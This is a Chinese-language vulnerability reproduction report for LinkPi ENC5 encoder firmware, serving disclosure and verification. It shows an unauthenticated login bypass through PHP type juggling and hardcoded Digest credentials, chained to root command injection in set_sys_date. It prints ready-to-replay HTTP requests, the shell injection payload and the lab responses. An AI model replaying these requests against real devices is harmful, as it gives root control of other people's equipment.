# VULN-lph-login-typejuggling-auth-bypass —— LinkPi ENC5 20260930 未认证认证绕过（`/link/User/lph_login` 弱类型口令比较 + `verify.php` 硬编码 Digest 凭据，已认证后 root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC5（HiSilicon HI3531DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`）
- 发现来源：本轮自审（Web PHP 面：`login.php`/`action.php` 会话与认证逻辑、`link/api/verify.php`、
  `link/api/user.php` 的逐功能点复核）
- 漏洞组件：
  - `/link/webflex/link/api/user.php` → `Link\Api\User::lph_login()`
  - `/link/webflex/link/api/verify.php` → `Link\Api\Verify::parse_verify()`（HTTP Digest 校验）
  - `/link/webflex/.htaccess`（nginx include）：`/link/<Class>/<func>` 改写为
    `monitor.php?class=$2&func=$3&verify=true&login=true`（正常带鉴权的 API 路由）
- 根因（两条独立缺陷叠加）：
  1. **弱类型口令比较（CWE-697）**：`lph_login()` 的校验为
     `if($index == -1 || $passwd != $passes[$index]['passwd'])`，其中 `$passwd` 直接取自
     `json_decode($user, true)`，可以是 JSON 布尔 `true`。PHP 8 中 `true != "<非空 md5 串>"`
     为 false（非空字符串转 bool 为 true），口令校验被绕过——对任意已存在账号
     （`admin` / `superadmin`）**无需知道口令**即可换取会话。
  2. **硬编码 Digest 凭据（CWE-798）**：`parse_verify()` 写死 `$user = ['admin'=>'admin']` 并据此
     重算 `md5(md5(user:realm:pass):nonce:nc:cnonce:qop:md5(METHOD:uri))`（realm `lph_http`），
     从不读取 `/link/config/passwd.json`。该凭据来自固件源码，改管理员口令后依然有效，
     且 `nonce` 不回查（任意 nonce 只要自洽即通过）。
- 触发：未认证 `POST /link/User/lph_login`，带上述固件内 Digest（`admin:admin`），
  body `{"username":"superadmin","passwd":true}` → `status=success`，返回
  `L-HASH`/`P-HASH`/`H-HASH`（sha1）与 `PHPSESSID`；随后在**正常带 gate 的路由**
  （`verify=true&login=true`）上以 Digest + 会话头调用 `Link\Api\*` 方法，
  再用 `System::set_sys_date` 的 `exec()` 拼接注入获得 root 命令执行。
- 可观察现象（对照 → 触发）：
  - 对照 1：`GET /dashboard.php` → **302** `/login.php`（页面级 `session.php` 门存在）
  - 对照 2：`POST /link/User/lph_login` 无 `Authorization` → **401** `认证失败`
  - 对照 3：Digest + `superadmin` 错误口令 → **200** `{"status":"error","msg":"用户名密码错误"}`
  - 触发：Digest + `{"username":"superadmin","passwd":true}` → **200** `status=success`，
    返回 40 位 hex 的 `L-HASH`/`P-HASH`/`H-HASH` 和 `PHPSESSID`
  - 对照 4：仅 Digest（无会话头）调用 `POST /link/System/get_ntpd` → `{"status":"error","msg":"请先登录"}`
  - 已认证：Digest + 会话头 → `{"status":"success",...}` → 实得
    `{"enable":false,"server":"ntp1.aliyun.com","interval":5}`
  - 影响：Digest + 会话头调用 `POST /link/System/set_sys_date`，`sysDate` 注入 shell
    → 读回文件含 `uid=0(root) gid=0(root) groups=0(root),1001(audio)`
  - 来源：同一 session 的注入命令把容器内 `/proc/net/tcp` 写到 `/link/config/` 读回，
    :80 的 `ESTABLISHED` 对端为 **192.168.65.1**（Docker Desktop 宿主转发地址，非容器回环）
- 证据（本目录）：
  - `evidence/VULN-lph-login-typejuggling-auth-bypass.pcap` —— 本次真实抓包（sha256/帧数见 `evidence/SHA256SUMS` 与 `MANIFEST.json`）
  - `poc/VULN-lph-login-typejuggling-auth-bypass.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告 —— 含 pcap 摘要、关键响应原文
- 估计严重度：CWE-287 + CWE-697 + CWE-798，CVSS 3.1
  `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8**
  （认证绕过直接落到已认证 `Link\Api\*`，其中 `System::set_sys_date` / `set_ntpd` 为以 root
  运行的 `exec()` 拼接，等于未认证 root RCE；php-fpm 以 `-R` root 运行）

## 2. 前置条件与边界

- 需要的配置：**无**。默认 `/link/webflex/.htaccess` 为 LPH 认证模式 0（`verify=true&login=true`），
  即 `verify.php` 的 Digest 校验与 `had_login()` 会话哈希校验都启用（`fac.php` 里可改模式）。
- 触发条件：能访问 Web 端口 80（真机默认 `192.168.88.88` 或用户配置的地址；本实验室经发布会端口 80）。
- **不需要**：不需要知道 `admin` 或 `superadmin` 的口令；不需要会话；不依赖 `monitor.php`
  的「省略 `verify`/`login` 参数」派发器缺陷（本条走的是完整带 gate 的 `/link/<Class>/<func>` 路由）。
  本 PoC 以 `superadmin` 为目标（其口令的固件默认哈希 `8136684ebace0b40094d37aecf66269f`
  在常见口令字典下未命中，即我们确实不知道它的口令）。
- 与已交付条目的关系（避免重复计数）：
  - 本条**独立根因**是认证逻辑本身：`lph_login()` 的弱类型比较 + `verify.php` 硬编码 Digest 凭据。
  - `System::set_sys_date` 的 `exec()` 拼接在 `REPORT-VULN-monitor-api-auth-bypass-rce.md` §2 已记为
    「同一根因、未单独出条目」；本条只把它当作**认证绕过的后果证据**，不把它当新根因。
  - 与 `VULN-default-admin-creds`（admin/admin 默认口令）不同：本条不需要口令，
    且即使管理员已改密（Digest 为硬编码、口令比较可按类型绕过）依旧成立。
- 明确不覆盖：改密后对 Digest 的实测（改密入口在已交付的 `relay.php` 面上，未在同一 PoC 内做
  状态变更）；ENC1v2/ENC1v3 与其它固件 build。

## 3. 复现环境

- **固件**：`rootfs-enc5-20260930.zip`，sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；
  解包 rootfs 的 `/link/webflex/link/api/user.php`、`/link/webflex/link/api/verify.php`、
  `/link/webflex/.htaccess`、`/link/config/passwd.json` 为 20260930 原样文件。
- **镜像**：`linkpi-enc5:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag），
  digest `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`；
  运行：`docker run -itdP --name linkpi_enc5_20260930_webphp <image>`（仅发布 80/tcp）；
  容器内 `nginx/1.22.1`、`PHP/8.0.28`（响应头 `Server` / `X-Powered-By`）、php-fpm `-R`（root）。
- 相关源码（固件原始文件，未修改）：
  - `link/api/user.php`：`public function lph_login($user) { $this->link_verify(false);
    $user = json_decode($user,true); ... if($index == -1 || $passwd != $passes[$index]['passwd']) ...
    $_SESSION['L-HASH']=...; }`
  - `link/api/verify.php`：`$user = ['admin'=>'admin'];`（parse_verify 内，硬编码）
  - `link/api/verify.php`：`link_verify($login = true)` 先按 `$_REQUEST['verify']=='true'` 走 Digest，
    再按 `$_REQUEST['login']=='true' && $login` 走 `had_login()`（比对 `HTTP_L_HASH`/`HTTP_P_HASH`/`HTTP_H_HASH` 与 `$_SESSION`）
  - `.htaccess`：`location /link {rewrite ^(.*)/link/([a-zA-Z0-9\_]+)/([a-zA-Z0-9\_]+)$ $1/link/monitor.php?class=$2&func=$3&verify=true&login=true last;}`

- ENC5 平台差异（与 ENCSH 20260930 逐文件对比，用于本次迁移核验）：
  - 芯片 **HI3531DV100**（`/link/config/hardware.json`：`fac=enc5`、`model=ENC5`；5 路 HDMI 编码器，
    `board.json` 的 `HDMI-A..HDMI-E` 5 个输入）。`/link/webflex` 全部 PHP（499 个文件）、
    `/link/shell/*` 脚本（23 个中 22 个；仅 `link/shell/init/chip.sh` 因芯片不同）、`/usr/nginx/conf/*`、
    `/usr/php/etc/*`、`usr/nginx/sbin/nginx`、`usr/php/sbin/php-fpm` 与 ENCSH 20260930
    **逐字节一致**（sha256 比对无差异）。
  - 二进制差异：`bin/busybox` 同为 BusyBox v1.20.2 但构建日期不同（ENC5 2017-11-24，ENCSH 2018-05-30）；
    `/link/bin/*` 的 vendor daemon（Encoder/NetManager/Logger/OLED/PortCtrl/avahi-daemon/
    dbus-daemon/mqtt/rtc/sls）与 `usr/lib/libLinkBase.so.1.0.0` 等库是 HI3531DV100 对应构建，
    sha256 与 ENCSH 不同；ENCSH 的 `/link/bin/Monitor` 在 ENC5 **不存在**（`app.sh` 的
    `mk_mon_monitor()` 也对 `3531DV100` 排除自动拉起），`/RPC6`→7020 默认无后端；
    ENC5 另带 `link/bin/PTZ`、`link/bin/dl_sdi_fw`（ENCSH 无）。
  - 文件差集：ENC5 新增 `link/config/audio/*`、`link/config/rpc.json`、`etc/openvpn/*`、
    `root/.ssh/*`、`ko/hi3531d_*.ko`、`ko/extdrv/*` 与 `/link/fac/{enc5,enc9,sdi,dsh,enc2}/*`；
    `/link/config` 下与硬件相关的 `board.json`/`hardware.json`/`gpio.json`/`group.json`/`config.json`/
    `videoBuffer.json`/`fac` 内容不同；`/link/config/passwd.json` 与 ENCSH 相同
    （`admin` md5 `21232f29...`、`superadmin` md5 `8136684e...`）。
  - ENC5 固件：`rootfs-enc5-20260930.zip`（75,119,340 字节，HTTP 200，Last-Modified 2026-10-10），
    zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；`rootfs.img`（UBI，92,798,976 字节）sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`；解包出 UBIFS 卷
    `1423782055/ubifs`（`ubireader_extract_files` + `tools/fix_perms.py` 还 inode 权限：
    dirs=311, files=1998, exec=872, links=1557）。
  - 镜像 `linkpi-enc5:20260930` digest `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`；`docker run -itdP` 只发布 80/tcp。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc5_20260930_webphp <image>
PORT=$(docker port linkpi_enc5_20260930_webphp 80/tcp | sed 's/.*://')
bash $KIT/scripts/repro-verify.sh poc/VULN-lph-login-typejuggling-auth-bypass.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-lph-login-typejuggling-auth-bypass \
    --capture-port "$PORT" --iface lo0 --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 发出的请求（均带 `X-Repro-Nonce`）：

| # | 方法/路径 | 角色 | 实测结果 |
|---|---|---|---|
| 1 | `GET /dashboard.php` | 对照 | 302 `/login.php` |
| 2 | `POST /link/User/lph_login`（无 Authorization） | 对照 | 401 `认证失败` |
| 3 | `POST /link/User/lph_login`（Digest + `{"username":"superadmin","passwd":"wrong-..."}`） | 对照 | 200 `status=error 用户名密码错误` |
| 4 | `POST /link/User/lph_login`（Digest + `{"username":"superadmin","passwd":true}`） | 触发 | 200 `status=success`，返回 `L-HASH`/`P-HASH`/`H-HASH` + `PHPSESSID` |
| 5 | `POST /link/System/get_ntpd`（仅 Digest，无会话头） | 对照 | 200 `status=error 请先登录` |
| 6 | `POST /link/System/get_ntpd`（Digest + 会话头） | 已认证 | 200 `status=success`，`data.server=ntp1.aliyun.com` |
| 7 | `POST /link/System/set_sys_date`（Digest + 会话头，`sysDate` 注入） | 影响 | 200 `status=success` |
| 8 | `GET /config/LPHAUTH_<nonce>_<rand>.txt` | 读回 | 200，含 nonce 标记 + `uid=0(root) gid=0(root) groups=0(root),1001(audio)` |
| 9 | `GET /config/LPHAUTH_<nonce>_<rand>_src.txt` | 来源 | 200，`/proc/net/tcp` 中 :80 `ESTABLISHED` 对端 `192.168.65.1` |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-5d076f79d4f19eb61e242d62
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=70d335b73ee4eca417aedc78938971bb; path=/
Location: /login.php
```

### 第 2 步：对照：`POST /link/User/lph_login` 不带 Digest 头 → 401

```http
POST /link/User/lph_login HTTP/1.1
Accept-Encoding: identity
Content-Length: 72
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-5d076f79d4f19eb61e242d62
Connection: close

{"username": "superadmin", "passwd": "008c5926ca861023c1d2a36653fd88e2"}
```

**关键响应**：

```http
HTTP/1.1 401 Unauthorized
Content-Type: application/json
Set-Cookie: PHPSESSID=500bc8064041a502dbc0c6a19e7212d7; path=/

{
    "data": "",
    "status": "error",
    "msg": "认证失败"
}
```

### 第 3 步：对照：Digest（硬编码 `admin:admin`）+ 错误口令 → 200 `用户名密码错误`

```http
POST /link/User/lph_login HTTP/1.1
Accept-Encoding: identity
Content-Length: 54
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
Authorization: Digest username="admin", realm="lph_http", nonce="5f4e3d2c1b0a9988", uri="/link/User/lph_login", qop=auth, nc=00000001, cnonce="lpcnonce01", response="d16e142bbcdbb6c551f3232fa910ce5a"
X-Repro-Nonce: RV-5d076f79d4f19eb61e242d62
Connection: close

{"username": "superadmin", "passwd": "wrong-c0439461"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=01a89a372afca7baee272688cd8344e7; path=/

{
    "data": "",
    "status": "error",
    "msg": "用户名密码错误"
}
```

### 第 4 步：触发：Digest + `{"username":"superadmin","passwd":true}`（JSON 布尔）→ 200 返回会话（`L-HASH`/`P-HASH`/`H-HASH` + `PHPSESSID`）

```http
POST /link/User/lph_login HTTP/1.1
Accept-Encoding: identity
Content-Length: 42
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
Authorization: Digest username="admin", realm="lph_http", nonce="5f4e3d2c1b0a9988", uri="/link/User/lph_login", qop=auth, nc=00000001, cnonce="lpcnonce01", response="d16e142bbcdbb6c551f3232fa910ce5a"
X-Repro-Nonce: RV-5d076f79d4f19eb61e242d62
Connection: close

{"username": "superadmin", "passwd": true}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=6b56583c4613aba4d5e14ea410471044; path=/

{
    "data": {
        "L-HASH": "e231ad20c69f412ce0850da675c234205c8c78b3",
        "P-HASH": "d254cc365484fd2b2348c50a4149741f18e41b56",
        "H-HASH": "94a51b1910ac21ec679f5a41ecdc3d395297c3b0",
        "Cookie": "PHPSESSID=6b56583c4613aba4d5e14ea410471044"
    },
    "status": "success",
    "msg": "登录成功"
}
```

### 第 5 步：对照：仅 Digest 调 `/link/System/get_ntpd` → 200 `请先登录`（普通路由要求 API 会话）

```http
POST /link/System/get_ntpd HTTP/1.1
Accept-Encoding: identity
Content-Length: 2
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
Authorization: Digest username="admin", realm="lph_http", nonce="5f4e3d2c1b0a9988", uri="/link/System/get_ntpd", qop=auth, nc=00000001, cnonce="lpcnonce01", response="734d8e6f9b4dfb53ed90b3a555004a4f"
X-Repro-Nonce: RV-5d076f79d4f19eb61e242d62
Connection: close

{}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=ffcd8219c7dd3d71473b3f7072913350; path=/

{
    "data": "",
    "status": "error",
    "msg": "请先登录"
}
```

### 第 6 步：利用：带伪造会话头调 `POST /link/System/set_sys_date` → 200 `success`（`sysDate` 注入 `; id >> …`）

```http
POST /link/System/set_sys_date HTTP/1.1
Accept-Encoding: identity
Content-Length: 312
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
Cookie: PHPSESSID=6b56583c4613aba4d5e14ea410471044
L-Hash: e231ad20c69f412ce0850da675c234205c8c78b3
P-Hash: d254cc365484fd2b2348c50a4149741f18e41b56
H-Hash: 94a51b1910ac21ec679f5a41ecdc3d395297c3b0
Authorization: Digest username="admin", realm="lph_http", nonce="5f4e3d2c1b0a9988", uri="/link/System/set_sys_date", qop=auth, nc=00000001, cnonce="lpcnonce01", response="f605942c2ad12426ec430e7cdd0c2ab6"
X-Repro-Nonce: RV-5d076f79d4f19eb61e242d62
Connection: close

{"sysDate": "2026/01/01/00:00:00; echo LPHAUTH_RV_5d076f79d4f19eb61e242d62_c0439461 > /link/config/LPHAUTH_RV_5d076f79d4f19eb61e242d62_c0439461.txt; id >> /link/config/LPHAUTH_RV_5d076f79d4f19eb61e242d62_c0439461.txt; cat /proc/net/tcp > /link/config/LPHAUTH_RV_5d076f79d4f19eb61e242d62_c0439461_src.txt; #/5/6"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "data": "",
    "status": "success",
    "msg": "执行完成"
}
```

### 第 7 步：读回：`GET /config/LPHAUTH_<nonce>_<rand>.txt` → `uid=0(root)`

```http
GET /config/LPHAUTH_RV_5d076f79d4f19eb61e242d62_c0439461.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-5d076f79d4f19eb61e242d62
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

LPHAUTH_RV_5d076f79d4f19eb61e242d62_c0439461
uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 8 步：来源：`GET /config/LPHAUTH_<nonce>_<rand>_src.txt`

```http
GET /config/LPHAUTH_RV_5d076f79d4f19eb61e242d62_c0439461_src.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-5d076f79d4f19eb61e242d62
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  11: 0B0011AC:0050 0141A8C0:8F31 01 00000000:00000000 00:00000000 00000000     0        0 453408292 1 0000000081dd1fb1 20 4 30 10 -1
  13: 0100007F:9DB2 0100007F:2328 01 00000000:00000000 00:00000000 00000000     0        …
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-lph-login-typejuggling-auth-bypass.pcap`
- 帧数：**120**；sha256：`b0b4bc062383c39729f860ce7135a1ae409341d8e48df9096ababdffe14b1b9c`
- 本次运行 nonce：`RV-5d076f79d4f19eb61e242d62`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 共 **9** 处，证明抓包来自本次 PoC 运行）
- 抓包参数：iface `lo0`，过滤 `tcp port 57353`（宿主发布端口）；时间窗 2026-12-20T02:14:48Z – 2026-12-20T02:14:49Z；状态目录 `~/.cache/vuln-repro-capture/`；`evidence/MAP.tsv` 已登记
- HTTP 请求/响应帧序列（tshark 复核：9 个 HTTP 请求、9 个 HTTP 响应）：
  - 帧 5 `GET /dashboard.php` → 帧 7 (**302**)
  - 帧 18 `POST /link/User/lph_login` → 帧 21 (**401**)
  - 帧 32 `POST /link/User/lph_login` → 帧 35 (**200**)
  - 帧 46 `POST /link/User/lph_login` → 帧 49 (**200**)
  - 帧 60 `POST /link/System/get_ntpd` → 帧 63 (**200**)
  - 帧 74 `POST /link/System/get_ntpd` → 帧 77 (**200**)
  - 帧 88 `POST /link/System/set_sys_date` → 帧 91 (**200**)
  - 帧 101 `GET /config/LPHAUTH_RV_5d076f79d4f19eb61e242d62_c0439461.txt` → 帧 103 (**200**)
  - 帧 113 `GET /config/LPHAUTH_RV_5d076f79d4f19eb61e242d62_c0439461_src.txt` → 帧 115 (**200**)

### 5.2 关键响应（本次抓包）

- 帧 7（stream 0）→ HTTP **302**（空 body）
- 帧 21（stream 1）→ HTTP **401**，body: `{ "data": "", "status": "error", "msg": "认证失败" }`
- 帧 35（stream 2）→ HTTP **200**，body: `{ "data": "", "status": "error", "msg": "用户名密码错误" }`
- 帧 49（stream 3）→ HTTP **200**，body: `{ "data": { "L-HASH": "e231ad20c69f412ce0850da675c234205c8c78b3", "P-HASH": "d254cc365484fd2b2348c50a4149741f18e41b56", "H-HASH": "94a51b1910ac21ec679…`
- 帧 63（stream 4）→ HTTP **200**，body: `{ "data": "", "status": "error", "msg": "请先登录" }`
- 帧 77（stream 5）→ HTTP **200**，body: `{ "data": { "enable": false, "server": "ntp1.aliyun.com", "interval": 5 }, "status": "success", "msg": "执行完成" }`
- 帧 91（stream 6）→ HTTP **200**，body: `{ "data": "", "status": "success", "msg": "执行完成" }`
- 帧 103（stream 7）→ HTTP **200**，body: `LPHAUTH_RV_5d076f79d4f19eb61e242d62_c0439461 uid=0(root) gid=0(root) groups=0(root),1001(audio)`
- 帧 115（stream 8）→ HTTP **200**，body: `sl local_address rem_address st tx_queue rx_queue tr tm->when retrnsmt uid timeout inode 0: 00000000:0058 00000000:0000 0A 00000000:00000000 00:000000…`

### 5.3 判定

- `repro-verify.sh` 动态验证结论：**PASS**（PoC 末行协议行与退出码 0 一致；PCAP 含本次 nonce）。
- PoC 协议行：`REPRO_VERDICT: PASS POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n    "data": {\n        "enable": false,\n        "server": "ntp1.aliyun.com",\n  '; GET /config/LPHAUTH_RV_5d076f79d4f19eb61e242d62_c0439461.txt -> 'LPHAUTH_RV_5d076f79d4f19eb61e242d62_c0439461 uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1`
- 判定依据与对照见 §1、§6；本次运行 full PoC 输出见抓包对应请求（`关键步骤 HTTP 报文` 节）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 对照 2 | `POST /link/User/lph_login` 无 Digest | 401 认证失败 | 401 |
| 对照 3 | Digest + 错误口令（superadmin） | error 用户名密码错误 | error |
| 触发 | Digest + `passwd:true`（superadmin） | success + L/P/H 哈希 + PHPSESSID | success |
| 对照 4 | 仅 Digest 调 `/link/System/get_ntpd` | error 请先登录 | error |
| 已认证 | Digest + 会话头调 `/link/System/get_ntpd` | success + ntp 配置 | success |
| 影响 | 已认证调 `/link/System/set_sys_date` 注入 | 读回 root `id` | `uid=0(root)` |
| 来源 | 容器 `/proc/net/tcp` :80 ESTABLISHED | 非回环对端 | `192.168.65.1` |

全部 8 项检查在 PoC 中均为 `[PASS]`，末行 `REPRO_VERDICT: PASS`。

## 7. 没测 / 未成功的部分（如实边界）

- **未实测「改密后 Digest 仍可用」**：`Conf::updatePasswdConf` 只在已交付的 `relay.php` 面上；
  同一 PoC 内做改密会改变设备状态且引入另一根因，故未做。源码可复核：`parse_verify()` 的
  `$user` 数组是字面量，不读 `passwd.json`。`lph_login()` 的类型绕过本身与口令哈希内容无关
  （已用未知口令的 `superadmin` 验证）。
- **另一条相关路径（未作为本条主证据）**：向带 gate 的改写路由追加重复查询参数也可让 gate 失效——
  `POST /link/User/lph_login?username=admin&passwd=true&verify=false`：nginx rewrite 末尾追加原始
  query，PHP 解析重复键取最后一个 `verify=false`（`$_REQUEST['verify']!='true'` → 跳过 Digest），
  且 `App::run()` 把超过 4 个 `&` 段的查询项解析为参数（`passwd=true` 被 `json_decode` 成布尔 true）。
  实测返回 `status=success`（完全不需要 Digest）。其根因属「`link_verify()` 依赖请求可控的
  `$_REQUEST` 参数」，与已交付 `VULN-monitor-api-auth-bypass-rce` 同类，故只在边界记录，不单列。
- **会话/登出细节（未出条目）**：`Set-Cookie: PHPSESSID=...; path=/` 未带 HttpOnly/Secure/SameSite
  （PHP 默认）；`Link\Ctx\Login::onLogout()` 只清 `$_SESSION['login']`，不清 `L-HASH/P-HASH/H-HASH`
  （`User::lph_logout()` 才 unset 三者）——实际利用需先拿到会话哈希，未达 ≥7.0，未出条目。
- **其它 `Link\Api\*` 方法**：均在 `monitor.php` 派发器面上（已交付条目），未见新的独立根因；
  `Local::*` 仍受 `REMOTE_ADDR === '127.0.0.1'` 限制（本实验室来源 192.168.65.1 被拒）。
- 不覆盖：ENC1v2/ENC1v3、其它固件 build、真机的 telnetd/ssh 面。

## 8. 参考

- 固件 `/link/webflex/link/api/user.php`、`/link/webflex/link/api/verify.php`、
  `/link/webflex/link/app.php`、`/link/webflex/.htaccess`、`/link/config/passwd.json`（20260930 原样）
- 已交付：`REPORT-VULN-monitor-api-auth-bypass-rce.md`（同派发器根因）、`REPORT-VULN-default-admin-creds.md`（默认口令）
